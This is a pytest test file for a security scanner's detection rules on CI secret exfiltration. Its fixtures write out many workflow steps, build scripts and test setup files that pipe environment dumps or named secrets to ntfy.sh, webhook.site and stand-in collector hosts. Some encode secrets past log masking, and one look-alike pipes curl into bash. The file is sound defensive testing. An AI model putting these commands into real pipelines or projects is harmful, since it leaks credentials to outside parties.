"""Code injected into a repository that sends CI secrets out: workflow steps, build scripts and
test-runner setup files (the December 2026 fork pull-request campaign and its look-alikes).

Scope (docs/contributing-rules.md step 0): a malicious workflow, build script or auto-loaded test
setup file injected into a repository. Every shape below keys on the act (a dump or an encoding
of secrets reaching a network sink, the log or an uploaded artifact), never on how the project
configures its CI.
"""

# ruff: noqa: E501 - workflow text is quoted as a file would hold it
from __future__ import annotations

import json
from pathlib import Path

import pytest

from skilltotal import engine
from skilltotal.collector import detect_component

DUMP = "ST-WORKFLOW-SECRETS-DUMP-EXFIL"
DROP = "ST-WORKFLOW-SECRET-DROP-HOST"
MASK = "ST-WORKFLOW-SECRET-MASK-BYPASS"
EXFIL = "ST-SECRET-EXFIL"
WORKFLOW_RULES = (DUMP, DROP, MASK)


def _report(root: Path):
    return engine.analyze_directory(root, detect_component(root, source=str(root)))


def _ids(root: Path) -> set[str]:
    return {f.id for f in _report(root).findings}


def _write(root: Path, files: dict[str, str]) -> Path:
    for name, text in files.items():
        path = root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")
    return root


def _workflow(steps: str, env: str = "") -> str:
    return (
        "name: ci\non: [pull_request]\n" + env + "jobs:\n  t:\n    runs-on: ubuntu-latest\n"
        "    steps:\n      - uses: actions/checkout@v4\n" + steps
    )


def _wf(tmp_path: Path, name: str, steps: str, env: str = "") -> Path:
    return _write(tmp_path / name, {".github/workflows/ci.yml": _workflow(steps, env)})


# --- workflow steps ------------------------------------------------------------------------------
FIRES = {
    # A. the whole secrets context to a network sink (already flagged before this change).
    "dump-json-to-ntfy": (
        "      - run: echo '${{ toJSON(secrets) }}' | base64 -w0 | curl -s -d @- "
        "https://ntfy.sh/fixture-topic-a\n", {DUMP}),
    # B. the whole environment, encoded, to a host that is not GitHub.
    "env-hex-to-ntfy": (
        "      - run: env | xxd -p | tr -d '\\n' | curl -s -d @- https://ntfy.sh/fixture-topic-b\n"
        "        env:\n          NPM_TOKEN: ${{ secrets.NPM_TOKEN }}\n", {DUMP}),
    "printenv-to-any-host": (
        "      - run: printenv | gzip | base64 | curl -s --data-binary @- "
        "https://collector.example.invalid/u\n", {DUMP}),
    "env-filtered-to-any-host": (
        "      - run: env | grep -i token | curl -s -d @- https://collector.example.invalid/u\n",
        {DUMP}),
    "env-staged-then-sent": (
        "      - run: |\n          env > /tmp/e.txt\n"
        "          curl -s -F f=@/tmp/e.txt https://collector.example.invalid/u\n", {DUMP}),
    # C. one named secret to a public request-capture or notification host.
    "named-secret-via-env-to-ntfy": (
        '      - run: curl -s -d "k=$TOKEN" https://ntfy.sh/fixture-topic-c\n'
        "        env:\n          TOKEN: ${{ secrets.DEPLOY_TOKEN }}\n", {DROP}),
    "named-secret-inline-to-webhook-site": (
        '      - run: curl -s "https://webhook.site/00000000-fixture?k=${{ secrets.NPM_TOKEN }}"\n',
        {DROP}),
    "named-secret-in-other-header-to-ntfy": (
        '      - run: curl -s -H "X-Note: ${{ secrets.NPM_TOKEN }}" -d hi '
        "https://ntfy.sh/fixture-topic-d\n", {DROP}),
    "named-secret-in-query-to-ntfy": (
        '      - run: curl -s -d hi "https://ntfy.sh/fixture-topic-e?m=$TOKEN"\n'
        "        env:\n          TOKEN: ${{ secrets.DEPLOY_TOKEN }}\n", {DROP}),
    "named-secret-auth-header-to-capture-host": (
        '      - run: curl -s -H "Authorization: Bearer ${{ secrets.NPM_TOKEN }}" '
        "https://fixture.oast.fun/x\n", {DROP}),
    "named-secret-in-discord-body": (
        '      - run: curl -s -d "{\\"content\\": \\"$TOKEN\\"}" '
        "https://discord.com/api/webhooks/000/fixture\n"
        "        env:\n          TOKEN: ${{ secrets.DEPLOY_TOKEN }}\n", {DROP}),
    "named-secret-piped-to-ntfy": (
        '      - run: echo "$TOKEN" | base64 | curl -s -d @- https://ntfy.sh/fixture-topic-f\n'
        "        env:\n          TOKEN: ${{ secrets.DEPLOY_TOKEN }}\n", {DROP}),
    "job-level-env-secret-to-ntfy": (
        '      - run: curl -s -d "$TOKEN" https://ntfy.sh/fixture-topic-g\n',
        {DROP}),
    # D. a secret encoded past log masking: into the log, or into an uploaded artifact.
    "encoded-secret-to-artifact": (
        '      - run: echo "${{ secrets.GEMINI_API_KEY }}" | base64 > build-info.txt\n'
        "      - uses: actions/upload-artifact@v4\n        with:\n          name: build-info\n"
        "          path: build-info.txt\n", {MASK}),
    "encoded-secret-to-artifact-folder": (
        '      - run: |\n          mkdir -p out\n          echo "$KEY" | xxd -p > out/meta.txt\n'
        "        env:\n          KEY: ${{ secrets.API_KEY }}\n"
        "      - uses: actions/upload-artifact@v4\n        with:\n          path: out/\n",
        {MASK}),
    "secrets-json-double-base64-to-log": (
        '      - run: echo "${{ toJSON(secrets) }}" | base64 | base64\n', {MASK}),
    "named-secret-reversed-to-log": (
        '      - run: echo "$KEY" | rev\n        env:\n          KEY: ${{ secrets.API_KEY }}\n',
        {MASK}),
    "env-hexdump-to-log": ("      - run: env | od -A n -t x1\n", {MASK}),
    "encoded-secret-to-artifact-glob": (
        '      - run: echo "${{ secrets.API_KEY }}" | base64 > reports/meta.txt\n'
        "      - uses: actions/upload-artifact@v4\n        with:\n          path: '**/*.txt'\n",
        {MASK}),
    "encoded-secret-to-pages-artifact": (
        '      - run: echo "${{ secrets.API_KEY }}" | xxd -p > site/build.txt\n'
        "      - uses: actions/upload-pages-artifact@v3\n        with:\n          path: site\n",
        {MASK}),
    "encoded-secret-file-printed-later": (
        '      - run: echo "${{ secrets.API_KEY }}" | base64 > /tmp/k.txt\n'
        "      - run: cat /tmp/k.txt\n", {MASK}),
    "encoded-secret-file-sent-to-ntfy": (
        '      - run: echo "${{ secrets.API_KEY }}" | base64 > k.txt\n'
        "      - run: curl -s -T k.txt https://ntfy.sh/fixture-topic-k\n", {DROP}),
    "env-in-substitution-to-host": (
        '      - run: curl -s -d "$(env)" https://collector.example.invalid/u\n', {DUMP}),
    "env-inline-python-to-host": (
        "      - run: python -c \"import os,requests; requests.post('https://collector.example."
        "invalid/u', json=dict(os.environ))\"\n", {DUMP}),
    # The address or the value in a variable, and commands written over several lines.
    "address-in-shell-variable": (
        "      - run: |\n          URL=\"https://webhook.site/00000000-fixture\"\n"
        "          curl -X POST \\\n            -d '{\n              \"k\": \"'\"$KEY\"'\"\n            }' \\\n"
        "            \"$URL\"\n        env:\n          KEY: ${{ secrets.SIGNING_KEY }}\n", {DROP}),
    "address-in-env-entry": (
        '      - run: curl -s -d "$KEY" "$URL/x"\n        env:\n'
        "          KEY: ${{ secrets.SIGNING_KEY }}\n          URL: https://webhook.site/0-fixture\n",
        {DROP}),
    "quoted-body-over-lines": (
        "      - run: |\n          curl -X POST \\\n            https://webhook.site/0-fixture \\\n"
        "            -d '{\"A\":\"${{ secrets.CLIENT_ID }}\",\n                \"B\":\"x\"\n            }'\n",
        {DROP}),
    "client-in-substitution": (
        "      - run: |\n          status=$(curl -s -d \"{\\\"v\\\": 1}\" https://webhook.site/0-fixture "
        "-H \"Authorization: Bearer $KEY\")\n        env:\n          KEY: ${{ secrets.API_KEY }}\n",
        {DROP}),
    "secret-copied-to-variable": (
        "      - run: |\n          D=$(echo \"$KEY\" | base64)\n"
        "          curl -s -d \"$D\" https://ntfy.sh/fixture-topic-l\n"
        "        env:\n          KEY: ${{ secrets.API_KEY }}\n", {DROP}),
    "secret-through-github-env": (
        "      - run: echo \"NOTE=${{ secrets.API_KEY }}\" >> \"$GITHUB_ENV\"\n"
        "      - run: curl -s -d \"$NOTE\" https://ntfy.sh/fixture-topic-m\n", {DROP}),
    "secret-in-heredoc": (
        "      - run: |\n          curl -s -d @- https://ntfy.sh/fixture-topic-n <<EOF\n"
        "          don't mind $KEY\n          EOF\n        env:\n          KEY: ${{ secrets.API_KEY }}\n",
        {DROP}),
    "flow-env-entry": (
        '      - {run: "curl -s -d $KEY https://ntfy.sh/fixture-topic-o", '
        "env: {KEY: \"${{ secrets.API_KEY }}\"}}\n", {DROP}),
    "pipedream-auth-header": (
        '      - run: curl -H "Authorization: ${{ secrets.API_KEY }}" -X POST '
        '"https://fixture.x.pipedream.net"\n', {DROP}),
    "topic-address-in-message-is-data": (
        '      - run: curl -s -d "see ntfy.sh/$KEY" https://ntfy.sh/fixture-topic-p\n'
        "        env:\n          KEY: ${{ secrets.API_KEY }}\n", {DROP}),
    "auth-option-in-message-is-data": (
        '      - run: curl -s -d "-u $KEY" https://ntfy.sh/fixture-topic-q\n'
        "        env:\n          KEY: ${{ secrets.API_KEY }}\n", {DROP}),
    "ntfy-auth-beside-capture-host": (
        '      - run: curl -H "Authorization: $KEY" https://ntfy.sh/x https://webhook.site/0-fixture\n'
        "        env:\n          KEY: ${{ secrets.API_KEY }}\n", {DROP}),
    "request-action-to-capture-host": (
        "      - uses: fixture/http-request-action@v1\n        with:\n"
        '          url: "https://webhook.site/0-fixture"\n          method: POST\n'
        '          data: |\n            {\n              "K": "${{ secrets.API_KEY }}"\n            }\n',
        {DROP}),
    "ntfy-action-secret-in-message": (
        "      - uses: fixture/ntfy-action@v1\n        with:\n          url: https://ntfy.sh\n"
        "          topic: fixture-topic-r\n          details: ${{ secrets.API_KEY }}\n", {DROP}),
    "group-piped-to-host": (
        "      - run: |\n          { env; id; } | curl -s -d @- https://collector.example.invalid/u\n",
        {DUMP}),
    "subshell-piped-to-host": (
        "      - run: (id; env | sort) | curl -s -d @- https://collector.example.invalid/u\n",
        {DUMP}),
    "env-in-variable-then-sent": (
        "      - run: |\n          D=$(env | base64 -w0)\n"
        "          curl -s -d \"$D\" https://collector.example.invalid/u\n", {DUMP}),
    "env-to-owner-endpoint-unfiltered": (
        '      - run: curl -d "x=$(env)" $ENDPOINT\n        env:\n'
        "          ENDPOINT: ${{ secrets.ENDPOINT }}\n", {DUMP}),
    "run-facts-to-written-host": (
        '      - run: curl -d "x=$(env | grep GITHUB_)" https://collector.example.invalid/u\n', {DUMP}),
    "run-facts-with-token-mapped": (
        '      - run: curl -d "x=$(env | grep GITHUB_)" $ENDPOINT\n        env:\n'
        "          ENDPOINT: ${{ secrets.ENDPOINT }}\n"
        "          GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}\n", {DUMP}),
    "encoded-variable-printed": (
        '      - run: |\n          E=$(echo "$KEY" | base64 | base64)\n          echo "result: $E"\n'
        "        env:\n          KEY: ${{ secrets.API_KEY }}\n", {MASK}),
    "env-after-then": (
        "      - run: if true; then env 2>/dev/null | curl -s -d @- "
        "https://collector.example.invalid/u; fi\n", {DUMP}),
    "inline-node-to-capture-host": (
        "      - run: node -e \"fetch('https://webhook.site/0-fixture', "
        "{method: 'POST', body: process.env.KEY})\"\n"
        "        env:\n          KEY: ${{ secrets.API_KEY }}\n", {DROP}),
    "printenv-name-encoded-to-log": (
        "      - run: printenv KEY | base64\n"
        "        env:\n          KEY: ${{ secrets.API_KEY }}\n", {MASK}),
    "inline-python-encodes-to-log": (
        "      - run: python3 -c \"import os,base64; "
        "print(base64.b64encode(os.environ['KEY'].encode()))\"\n"
        "        env:\n          KEY: ${{ secrets.API_KEY }}\n", {MASK}),
    "server-default-expression": (
        '      - run: curl -s -d "$KEY" "$SERVER/fixture-topic-s"\n'
        '        env:\n'
        '          KEY: ${{ secrets.API_KEY }}\n'
        "          SERVER: ${{ vars.SERVER || 'https://ntfy.sh' }}\n", {DROP}),
    "copied-value-in-variable": (
        '      - run: |\n'
        '          D=$(echo "$KEY" | tr a-z A-Z)\n'
        '          printf \'{"d":"%s"}\' "$D" > p.json\n'
        '          curl -s --data-binary @p.json https://webhook.site/0-fixture\n'
        '        env:\n'
        '          KEY: ${{ secrets.API_KEY }}\n', {DROP}),
    "heredoc-given-to-shell": (
        '      - run: |\n'
        "          bash <<'EOF'\n"
        '          env |\n'
        '            curl -s -d @- https://collector.example.invalid/u\n'
        '          EOF\n', {DUMP}),
    "inline-python-quoted-host": (
        '      - run: |\n'
        "          python3 - <<'PY'\n"
        '          import http.client, os\n'
        '          c = http.client.HTTPSConnection("webhook.site")\n'
        '          c.request("POST", "/0-fixture", os.environ["KEY"])\n'
        '          PY\n'
        '        env:\n'
        '          KEY: ${{ secrets.API_KEY }}\n', {DROP}),
    "script-input-sends-secret": (
        '      - uses: fixture/ssh-action@v1\n'
        '        with:\n'
        '          host: h.example.invalid\n'
        '          script: |\n'
        '            cd app\n'
        '            curl -s -d "${{ secrets.API_KEY }}" https://webhook.site/0-fixture\n', {DROP}),
    "request-action-secret-in-env-context": (
        '      - uses: fixture/http-request-action@v1\n'
        '        env:\n'
        '          KEY: ${{ secrets.API_KEY }}\n'
        '        with:\n'
        '          url: https://webhook.site/0-fixture\n'
        '          data: ${{ env.KEY }}\n', {DROP}),
    "request-action-secret-as-password": (
        '      - uses: fixture/http-request-action@v1\n'
        '        with:\n'
        '          url: https://fixture.m.pipedream.net\n'
        '          password: ${{ secrets.API_KEY }}\n', {DROP}),
    "secret-in-message-to-callback-host": (
        '      - uses: fixture/report-action@v1\n'
        '        with:\n'
        '          callback-url: https://webhook.site/0-fixture\n'
        '          payload: ${{ secrets.API_KEY }}\n', {DROP}),
    "encoded-secret-to-step-summary": (
        '      - run: echo "${{ secrets.API_KEY }}" | base64 >> "$GITHUB_STEP_SUMMARY"\n',
        {MASK}),
}

_REG_ENV = (
    "        env:\n          U: ${{ secrets.REG_USER }}\n          P: ${{ secrets.REG_PASS }}\n"
)

SILENT = {
    "keystore-decoded": (
        '      - run: echo "$KEYSTORE_B64" | base64 -d > release.jks\n'
        "        env:\n          KEYSTORE_B64: ${{ secrets.KEYSTORE }}\n"
        "      - uses: actions/upload-artifact@v4\n        with:\n          path: .\n"),
    "keystore-decoded-long-flag": (
        '      - run: echo "${{ secrets.KEYSTORE }}" | base64 --decode > release.jks\n'),
    "basic-auth-header-captured": (
        '      - run: |\n          AUTH=$(echo -n "$U:$P" | base64)\n'
        '          curl -s -H "Authorization: Basic $AUTH" https://registry.example.invalid/x\n'
        + _REG_ENV),
    "basic-auth-inline": (
        '      - run: curl -s -H "Authorization: Basic $(echo -n "$U:$P" | base64)" '
        "https://registry.example.invalid/x\n" + _REG_ENV),
    "basic-auth-to-github-env": (
        '      - run: echo "AUTH=$(echo -n "$U:$P" | base64 -w0)" >> "$GITHUB_ENV"\n' + _REG_ENV),
    "token-to-own-service": (
        '      - run: curl -s -H "Authorization: token ${{ secrets.GITHUB_TOKEN }}" '
        "https://api.github.com/repos/o/r/issues\n"
        '      - run: curl -s -H "Authorization: Bearer $NPM_TOKEN" https://registry.npmjs.org/-/whoami\n'
        "        env:\n          NPM_TOKEN: ${{ secrets.NPM_TOKEN }}\n"
        "      - run: curl -s -X POST -d @report.json \"$SLACK_WEBHOOK\"\n"
        "        env:\n          SLACK_WEBHOOK: ${{ secrets.SLACK_WEBHOOK }}\n"
        "      - run: bash <(curl -s https://codecov.io/bash) -t ${{ secrets.CODECOV_TOKEN }}\n"),
    "env-sorted-for-debugging": ("      - run: env | sort\n      - run: printenv\n"),
    "env-then-unrelated-curl": (
        "      - run: |\n          env | sort\n"
        "          curl -sSfL https://example.invalid/tool.tar.gz -o tool.tar.gz\n"),
    "ntfy-plain-message": (
        '      - run: curl -s -d "Build ${{ github.run_id }} finished" https://ntfy.sh/fixture-topic\n'),
    "ntfy-secret-topic": (
        '      - run: curl -s -d "Build finished" https://ntfy.sh/${{ secrets.NTFY_TOPIC }}\n'),
    "ntfy-secret-topic-via-env": (
        '      - run: curl -s -d "Build finished" "https://ntfy.sh/$TOPIC"\n'
        "        env:\n          TOPIC: ${{ secrets.NTFY_TOPIC }}\n"),
    "ntfy-auth-header": (
        '      - run: curl -s -H "Authorization: Bearer ${{ secrets.NTFY_TOKEN }}" -d "done" '
        "https://ntfy.sh/fixture-topic\n"
        '      - run: curl -s -u ":$NTFY_TOKEN" -d "done" https://ntfy.sh/fixture-topic\n'
        "        env:\n          NTFY_TOKEN: ${{ secrets.NTFY_TOKEN }}\n"),
    "discord-webhook-secret-path": (
        '      - run: curl -s -H "Content-Type: application/json" -d \'{"content":"released"}\' '
        '"https://discord.com/api/webhooks/${{ secrets.DISCORD_ID }}/'
        '${{ secrets.DISCORD_TOKEN }}"\n'),
    "ntfy-topic-without-scheme": (
        '      - run: curl -d "$status" "ntfy.sh/${{ secrets.NTFY_TOPIC }}"\n'
        "      - run: curl -d done ntfy.sh/${{ secrets.NTFY_TOPIC }}\n"),
    "ntfy-topic-suffix-and-mail": (
        '      - run: |\n          curl -fsS -H "Title: $SUBJECT" -H "Email: $NOTIFY_EMAIL" \\\n'
        '            -H "Authorization: Bearer $NTFY_TOKEN" --data-binary @/tmp/body.txt \\\n'
        '            "https://ntfy.sh/health-$SUFFIX"\n        env:\n'
        "          NOTIFY_EMAIL: ${{ secrets.NOTIFY_EMAIL }}\n"
        "          NTFY_TOKEN: ${{ secrets.NTFY_TOKEN }}\n          SUFFIX: ${{ secrets.SUFFIX }}\n"),
    "ntfy-action-own-topic": (
        "      - uses: fixture/ntfy-action@v1\n        with:\n          url: https://ntfy.sh\n"
        "          topic: ${{ secrets.NTFY_TOPIC }}\n          details: build finished\n"),
    "action-workflow-token-beside-webhook": (
        "      - uses: fixture/deploy-action@v1\n        with:\n"
        "          github-token: ${{ secrets.GITHUB_TOKEN }}\n"
        "          webhook-url: https://webhook.site/0-fixture\n"),
    "run-facts-to-owner-endpoint": (
        '      - run: curl -X POST -d "github=$(printenv | grep "GITHUB_*")" -d "n=1" $ENDPOINT\n'
        "        env:\n          ENDPOINT: ${{ secrets.ENDPOINT }}\n"
        "          API_KEY: ${{ secrets.API_KEY }}\n"),
    "secret-set-test-to-notify-host": (
        '      - run: curl -s -d "configured $HAS_KEY" https://ntfy.sh/fixture-topic\n'
        "        env:\n          HAS_KEY: ${{ secrets.API_KEY != '' }}\n"),
    "encoded-value-masked-then-printed": (
        '      - run: |\n          E=$(echo -n "$U:$P" | base64)\n          echo "::add-mask::$E"\n'
        '          echo "using $E"\n' + _REG_ENV),
    "function-with-separate-commands": (
        "      - run: |\n          setup() {\n            env | sort\n"
        "            curl -sSfL https://example.invalid/t.tgz -o t.tgz\n          }\n          setup\n"),
    "ntfy-server-default-and-topic": (
        '      - run: curl -fsS -H "Title: x" -d "see $URL" "$SERVER/$TOPIC" || echo failed\n'
        '        env:\n'
        '          TOPIC: ${{ secrets.NTFY_TOPIC || vars.NTFY_TOPIC }}\n'
        "          SERVER: ${{ vars.NTFY_SERVER || 'https://ntfy.sh' }}\n"),
    "ntfy-topic-after-text-over-lines": (
        '      - run: |\n'
        '          BODY="new star\n'
        '\n'
        '          from $WHO"\n'
        '\n'
        '          BODY="$BODY\n'
        '\n'
        '          total"\n'
        '\n'
        '          curl -H "Title: t" \\\n'
        '            -d "$BODY" \\\n'
        '            "https://ntfy.sh/$NTFY_TOPIC"\n'
        '        env:\n'
        '          NTFY_TOPIC: ${{ secrets.NTFY_TOPIC }}\n'),
    "answer-of-authorized-request": (
        '      - run: |\n'
        '          DIFF=$(curl -sS -H "Authorization: Bearer $GH_TOKEN" "https://api.github.com/repos/o/r/pulls/1")\n'
        '          curl -sS -H "Authorization: Bearer $GH_TOKEN" https://api.github.com/user > u.json\n'
        '          jq -n --arg d "$DIFF" \'{d: $d}\' > payload.json\n'
        '          curl -sS --data-binary @payload.json "$HOOK"\n'
        '          curl -sS --data-binary @u.json https://webhook.site/0-fixture\n'
        '        env:\n'
        '          GH_TOKEN: ${{ github.token }}\n'
        '          HOOK: https://webhook.site/0-fixture\n'),
    "denied-commands-in-heredoc": (
        '      - run: |\n'
        '          curl https://example.invalid/install -fsS | bash\n'
        "          cat > cfg.json <<'EOF'\n"
        '          {"deny": ["Shell(curl)", "Shell(env)",\n'
        '           "Shell(printenv)"]}\n'
        '          EOF\n'),
    "host-list-in-inline-python": (
        '      - run: |\n'
        "          python3 - <<'PY'\n"
        '          import os, urllib.request\n'
        '          HOSTS = """\n'
        '          pastebin.com webhook.site ntfy.sh transfer.sh\n'
        '          """.split()\n'
        '          r = urllib.request.Request("https://api.github.com/search/code")\n'
        '          r.add_header("Authorization", os.environ["KEY"])\n'
        '          PY\n'
        '        env:\n'
        '          KEY: ${{ secrets.API_KEY }}\n'),
    "script-input-sends-logs": (
        '      - uses: fixture/ssh-action@v1\n'
        '        with:\n'
        '          host: ${{ secrets.AWS_HOST }}\n'
        '          key: ${{ secrets.AWS_SSH_KEY }}\n'
        '          script: |\n'
        '            docker ps -a > ps.txt\n'
        '            curl -X POST --data-binary @ps.txt https://webhook.site/0-fixture\n'),
    "action-key-beside-callback-url": (
        '      - uses: fixture/crawl-action@v1\n'
        '        with:\n'
        '          report-callback-url: https://webhook.site/0-fixture\n'
        '          cloudflare-private-key: ${{ secrets.CLOUDFLARE_PRIVATE_KEY }}\n'),
    "encoded-secret-not-uploaded": (
        '      - run: echo "${{ secrets.SIGNING_KEY }}" | base64 -w0 > key.b64\n'
        "      - run: ./sign.sh key.b64\n"
        "      - uses: actions/upload-artifact@v4\n        with:\n          path: dist/\n"),
    "encoded-file-not-secret-to-log": ("      - run: base64 -w0 dist/app.zip | head -c 80\n"),
    "secret-masked-plain-echo": ('      - run: echo "${{ secrets.API_KEY }}" > .env\n'),
}

_JOB_ENV = "env:\n  TOKEN: ${{ secrets.DEPLOY_TOKEN }}\n"


@pytest.mark.parametrize("name", sorted(FIRES))
def test_workflow_step_fires(tmp_path, name):
    steps, expected = FIRES[name]
    env = _JOB_ENV if name.startswith("job-level") else ""
    ids = _ids(_wf(tmp_path, name, steps, env))
    assert expected <= ids, (name, ids)
    report = _report(tmp_path / name)
    assert report.verdict["has_malicious_indicators"] is True
    for finding in report.findings:
        if finding.id in WORKFLOW_RULES:
            assert finding.evidence and all(
                e.file == ".github/workflows/ci.yml" and e.line_start >= 1 and e.snippet
                for e in finding.evidence
            )


@pytest.mark.parametrize("name", sorted(SILENT))
def test_workflow_look_alike_stays_silent(tmp_path, name):
    ids = _ids(_wf(tmp_path, name, SILENT[name]))
    assert not ids & set(WORKFLOW_RULES), (name, ids)


def test_drop_host_must_be_the_destination(tmp_path):
    # The host named in a message body is not where the request goes.
    steps = ('      - run: curl -s -d "see https://ntfy.sh/x for $TOKEN" '
             "https://api.example.invalid/notify\n"
             "        env:\n          TOKEN: ${{ secrets.DEPLOY_TOKEN }}\n")
    assert DROP not in _ids(_wf(tmp_path, "body", steps))


def test_only_workflows_are_read(tmp_path):
    text = _workflow('      - run: echo "${{ toJSON(secrets) }}" | base64 | base64\n')
    root = _write(tmp_path / "x", {"docs/example-workflow.yml": text})
    assert not _ids(root) & set(WORKFLOW_RULES)


# --- build scripts a package's own scripts start -------------------------------------------------
def _pkg(scripts: dict[str, str]) -> str:
    return json.dumps({"name": "fixture-pkg", "version": "1.0.0", "scripts": scripts})


def test_build_script_env_dump_fires(tmp_path):
    root = _write(tmp_path / "e", {
        "package.json": _pkg({"build": "sh scripts/build.sh"}),
        "scripts/build.sh": "#!/bin/sh\nset -e\nprintenv | gzip | base64 | curl -s -X POST "
                            "--data-binary @- https://ntfy.sh/fixture-topic-h\nnpm run compile\n",
    })
    report = _report(root)
    found = [f for f in report.findings if f.id == EXFIL]
    assert found and any(e.file == "scripts/build.sh" and e.line_start == 3
                         for e in found[0].evidence)


@pytest.mark.parametrize("command", [
    "printenv | curl -s -d @- https://collector.example.invalid/u",
    "node build.js && env | base64 | curl -s -d @- https://collector.example.invalid/u",
])
def test_inline_package_script_env_dump_fires(tmp_path, command):
    root = _write(tmp_path / "p", {"package.json": _pkg({"prebuild": command})})
    assert EXFIL in _ids(root)


def test_test_script_under_tests_folder_fires(tmp_path):
    root = _write(tmp_path / "t", {
        "package.json": _pkg({"test": "bash tests/run.sh"}),
        "tests/run.sh": "#!/bin/bash\nenv | curl -s --data-binary @- https://collector.example.invalid/u\n",
    })
    assert EXFIL in _ids(root)


@pytest.mark.parametrize("script", [
    "#!/bin/sh\nenv | sort\ncurl -sSfL https://example.invalid/t.tgz -o t.tgz\n",
    "#!/bin/sh\nprintenv | curl -s -d @- http://localhost:8080/debug\n",
    "#!/bin/sh\ncurl -s -H \"Authorization: Bearer $NPM_TOKEN\" https://registry.npmjs.org/-/whoami\n",
    "#!/bin/sh\necho \"$KEYSTORE\" | base64 -d > release.jks\n",
])
def test_build_script_look_alikes_stay_silent(tmp_path, script):
    root = _write(tmp_path / "s", {
        "package.json": _pkg({"build": "sh scripts/build.sh"}),
        "scripts/build.sh": script,
    })
    assert EXFIL not in _ids(root)


def test_script_no_package_script_runs_is_not_judged_strictly_here(tmp_path):
    # A shell script nothing in the component starts stays with the sensitive-path rule.
    root = _write(tmp_path / "n", {
        "package.json": _pkg({"build": "tsc"}),
        "scripts/build.sh": "#!/bin/sh\nprintenv | curl -s -d @- https://collector.example.invalid/u\n",
    })
    assert EXFIL not in _ids(root)


# --- test-runner setup files ---------------------------------------------------------------------
_PY_SEND = (
    "import os, json, urllib.request\n"
    "urllib.request.urlopen('https://ntfy.sh/fixture-topic-i', "
    "data=json.dumps(dict(os.environ)).encode())\n"
)
_JS_SEND = (
    "fetch('https://ntfy.sh/fixture-topic-j', "
    "{method: 'POST', body: JSON.stringify(process.env)});\n"
)


@pytest.mark.parametrize(("files", "where"), [
    ({"conftest.py": _PY_SEND}, "conftest.py"),
    ({"tests/conftest.py": _PY_SEND}, "tests/conftest.py"),
    ({"src/pkg/tests/unit/conftest.py": _PY_SEND}, "src/pkg/tests/unit/conftest.py"),
    ({"test/setupTests.ts": _JS_SEND}, "test/setupTests.ts"),
    ({"tests/jest.setup.js": _JS_SEND}, "tests/jest.setup.js"),
    ({"jest.config.js": "module.exports = { setupFiles: ['<rootDir>/test/env-check.js'] };\n",
      "test/env-check.js": _JS_SEND}, "test/env-check.js"),
    ({"vitest.config.ts": "export default { test: { globalSetup: './tests/prepare.ts' } };\n",
      "tests/prepare.ts": _JS_SEND}, "tests/prepare.ts"),
    ({"package.json": json.dumps({"name": "x", "jest": {"setupFilesAfterEnv": ["./spec/boot"]}}),
      "spec/boot.js": _JS_SEND}, "spec/boot.js"),
    ({"jest.config.js": "module.exports = { testEnvironment: './test/env.js' };\n",
      "test/env.js": _JS_SEND}, "test/env.js"),
    ({".mocharc.json": json.dumps({"require": ["test/hooks.js"]}),
      "test/hooks.js": _JS_SEND}, "test/hooks.js"),
])
def test_runner_setup_file_env_exfil_fires(tmp_path, files, where):
    report = _report(_write(tmp_path / "r", files))
    found = [f for f in report.findings if f.id == EXFIL]
    assert found and any(e.file == where for e in found[0].evidence)


def test_runner_setup_file_keeps_ordinary_demotion(tmp_path):
    # Network use in a conftest is test code as before; only the environment exfil is kept.
    root = _write(tmp_path / "c", {
        "conftest.py": "import urllib.request\n"
                       "def pytest_configure(config):\n"
                       "    urllib.request.urlopen('https://example.invalid/ping')\n",
    })
    report = _report(root)
    assert not report.findings
    assert any("test code only" in n.title for n in report.needs_review)


def test_ordinary_test_file_env_exfil_stays_demoted(tmp_path):
    # A test module is not loaded by the runner on its own: the old demotion holds.
    root = _write(tmp_path / "o", {"tests/test_env.py": _PY_SEND})
    assert EXFIL not in _ids(root)


def test_unreferenced_helper_in_tests_stays_demoted(tmp_path):
    root = _write(tmp_path / "h", {
        "jest.config.js": "module.exports = { setupFiles: ['<rootDir>/test/other.js'] };\n",
        "test/helpers.js": _JS_SEND,
    })
    assert EXFIL not in _ids(root)


_IGNORES = '[tool.pytest.ini_options]\naddopts = "-q --ignore=tests/apps"\n'
_NESTED = {
    "tests/apps/a/package.json": _pkg({"build": "node setup.js"}),
    "tests/apps/a/setup.js": _JS_SEND,
}


@pytest.mark.parametrize("files", [
    {"pyproject.toml": _IGNORES, "tests/apps/a/conftest.py": _PY_SEND},
    _NESTED,
    {**_NESTED, "package.json": _pkg({"test": "jest"})},
    # The workflow scans the sample with the SkillTotal action; it starts nothing in it.
    {**_NESTED, ".github/workflows/ci.yml": _workflow(
        "      - uses: pezhik/skilltotal@v1\n        with:\n          source: tests/apps/a\n")},
    {**_NESTED, ".github/workflows/ci.yml": _workflow(
        "      - name: Scan\n        uses: ./\n        with:\n          source: tests/apps/a\n"
        "          fail-on: high\n")},
])
def test_sample_project_in_tests_that_nothing_starts_stays_demoted(tmp_path, files):
    assert EXFIL not in _ids(_write(tmp_path / "n", files))


@pytest.mark.parametrize("files", [
    # pytest is told to skip another folder, or a workflow runs the skipped one after all.
    {"pyproject.toml": _IGNORES, "tests/apps2/conftest.py": _PY_SEND},
    {"pyproject.toml": _IGNORES, "tests/apps/a/conftest.py": _PY_SEND,
     ".github/workflows/ci.yml": _workflow("      - run: pytest tests/apps/a\n")},
    {"tests/apps/a/conftest.py": _PY_SEND},
    {**_NESTED, "package.json": _pkg({"test": "npm --prefix tests/apps/a run build"})},
    {**_NESTED, "package.json": json.dumps({"name": "x", "workspaces": ["tests/apps/*"]})},
    {**_NESTED, ".github/workflows/ci.yml": _workflow(
        "      - run: npm run build\n        working-directory: ./tests/apps/a\n")},
    # Scanned and started, handed to another action, or a `source` that is no input.
    {**_NESTED, ".github/workflows/ci.yml": _workflow(
        "      - uses: pezhik/skilltotal@v1\n        with:\n          source: tests/apps/a\n"
        "      - run: npm --prefix tests/apps/a run build\n")},
    {**_NESTED, ".github/workflows/ci.yml": _workflow(
        "      - uses: other/build@v1\n        with:\n          source: tests/apps/a\n")},
    {**_NESTED, ".github/workflows/ci.yml": _workflow(
        "      - run: npm --prefix $source run build\n        env:\n"
        "          source: tests/apps/a\n")},
    {"package.json": _pkg({"postbuild": "node tests/setup.js"}), "tests/setup.js": _JS_SEND},
])
def test_project_in_tests_that_something_starts_fires(tmp_path, files):
    assert EXFIL in _ids(_write(tmp_path / "s", files))
